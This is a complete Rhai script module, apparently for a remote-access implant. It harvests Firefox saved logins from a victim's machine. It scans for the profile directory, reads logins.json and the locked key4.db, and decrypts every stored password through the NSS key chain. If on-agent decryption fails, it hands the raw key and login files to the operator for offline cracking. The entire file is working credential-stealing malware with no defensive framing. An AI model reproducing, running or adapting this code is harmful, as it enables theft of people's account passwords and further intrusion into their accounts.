// cred_firefox.rhai - Firefox saved-login harvester with on-agent NSS
// decryption.
//
// Flow:
// 1. Resolve the profile directory (arg or default-location scan).
// 2. Snapshot key4.db (WAL-aware) and read logins.json.
// 3. internal_firefox_nss_decrypt runs the full chain: global salt ->
// password-check verify -> nssPrivate.a11 master-key unwrap (legacy
// 3DES or PBES2/AES-256) -> per-login decrypt.
// 4. When decryption fails (master password set, unsupported scheme) the
// raw artifacts (key4.db + logins.json, base64) are included so the
// operator can decrypt offline with firefox_decrypt.
//
// Optional args: args[0] = Firefox profile directory (default: scan),
// args[1] = master password (default: none).
// Output: one JSON document on stdout (lands in the Jobs panel / history).

// rhai String.replace mutates in place and returns () - do not chain it.
fn esc(s) {
    s.replace("\\", "\\\\");
    s.replace("\"", "\\\"");
    return s;
}

// Find the first Firefox profile directory holding a logins.json under a
// Profiles root. Returns "" when none is found.
fn scan_profile(root) {
    let listing = internal_ls(root);
    if internal_json_get(listing, "error") != "null" { return ""; }
    let i = 0;
    loop {
        let name = internal_json_get(listing, i.to_string() + ".name");
        if name == "null" { break; }
        let is_dir = internal_json_get(listing, i.to_string() + ".is_dir") == "true";
        if is_dir {
            let full = root + "/" + name;
            if internal_exists(full + "/logins.json") == "true" { return full; }
        }
        i += 1;
    }
    return "";
}

let profile = if args.len() > 0 { args[0] } else { "" };
let master_pw = if args.len() > 1 { args[1] } else { "" };
let is_windows = internal_env("SystemRoot").contains("Windows");

if profile == "" {
    if is_windows {
        profile = scan_profile(internal_env("APPDATA") + "\\Mozilla\\Firefox\\Profiles");
    } else {
        profile = scan_profile(internal_env("HOME") + "/.mozilla/firefox");
    }
}
if profile == "" {
    return "cred_firefox: no Firefox profile with logins.json found - pass the profile directory explicitly";
}

print_log("cred_firefox: reading profile " + profile);

let logins_hex = internal_read_bytes(profile + "/logins.json");
if logins_hex.starts_with("Error:") {
    return "cred_firefox: " + logins_hex;
}
let key4_b64 = internal_sqlite_locked_read(profile + "/key4.db");
if key4_b64.starts_with("Error:") {
    return "cred_firefox: " + key4_b64;
}
let pw_b64 = if master_pw == "" { "" } else { internal_base64_encode(master_pw) };

let result = internal_firefox_nss_decrypt("hex:" + logins_hex, key4_b64, pw_b64);
if result.starts_with("Error:") {
    // Honest fallback: report ciphertext + raw artifacts for offline work.
    print_log("cred_firefox: on-agent decrypt failed: " + result);
    return "{\"source\":\"firefox_logins\",\"decrypted\":0" +
           ",\"note\":\"" + esc(result) + " - artifacts included for offline decryption (firefox_decrypt)" +
           "\",\"artifacts\":{\"key4_db_b64\":\"" + key4_b64 +
           "\",\"logins_json_b64\":\"" + internal_base64_encode_hex(logins_hex) + "\"}}";
}

let count = 0;
let decrypted = 0;
loop {
    let host = internal_json_get(result, "rows." + count + ".hostname");
    if host == "null" { break; }
    if internal_json_get(result, "rows." + count + ".note") == "null" {
        decrypted += 1;
    }
    count += 1;
}
let key_algo = internal_json_get(result, "key_algo");

print_log("cred_firefox: " + count + " logins, " + decrypted + " decrypted (key: " + key_algo + ")");
// internal_json_get serializes non-string values, so "rows" comes back raw.
return "{\"source\":\"firefox_logins\",\"logins\":" + count + ",\"decrypted\":" + decrypted +
       ",\"key_algo\":\"" + key_algo + "\",\"rows\":" + internal_json_get(result, "rows") + "}";
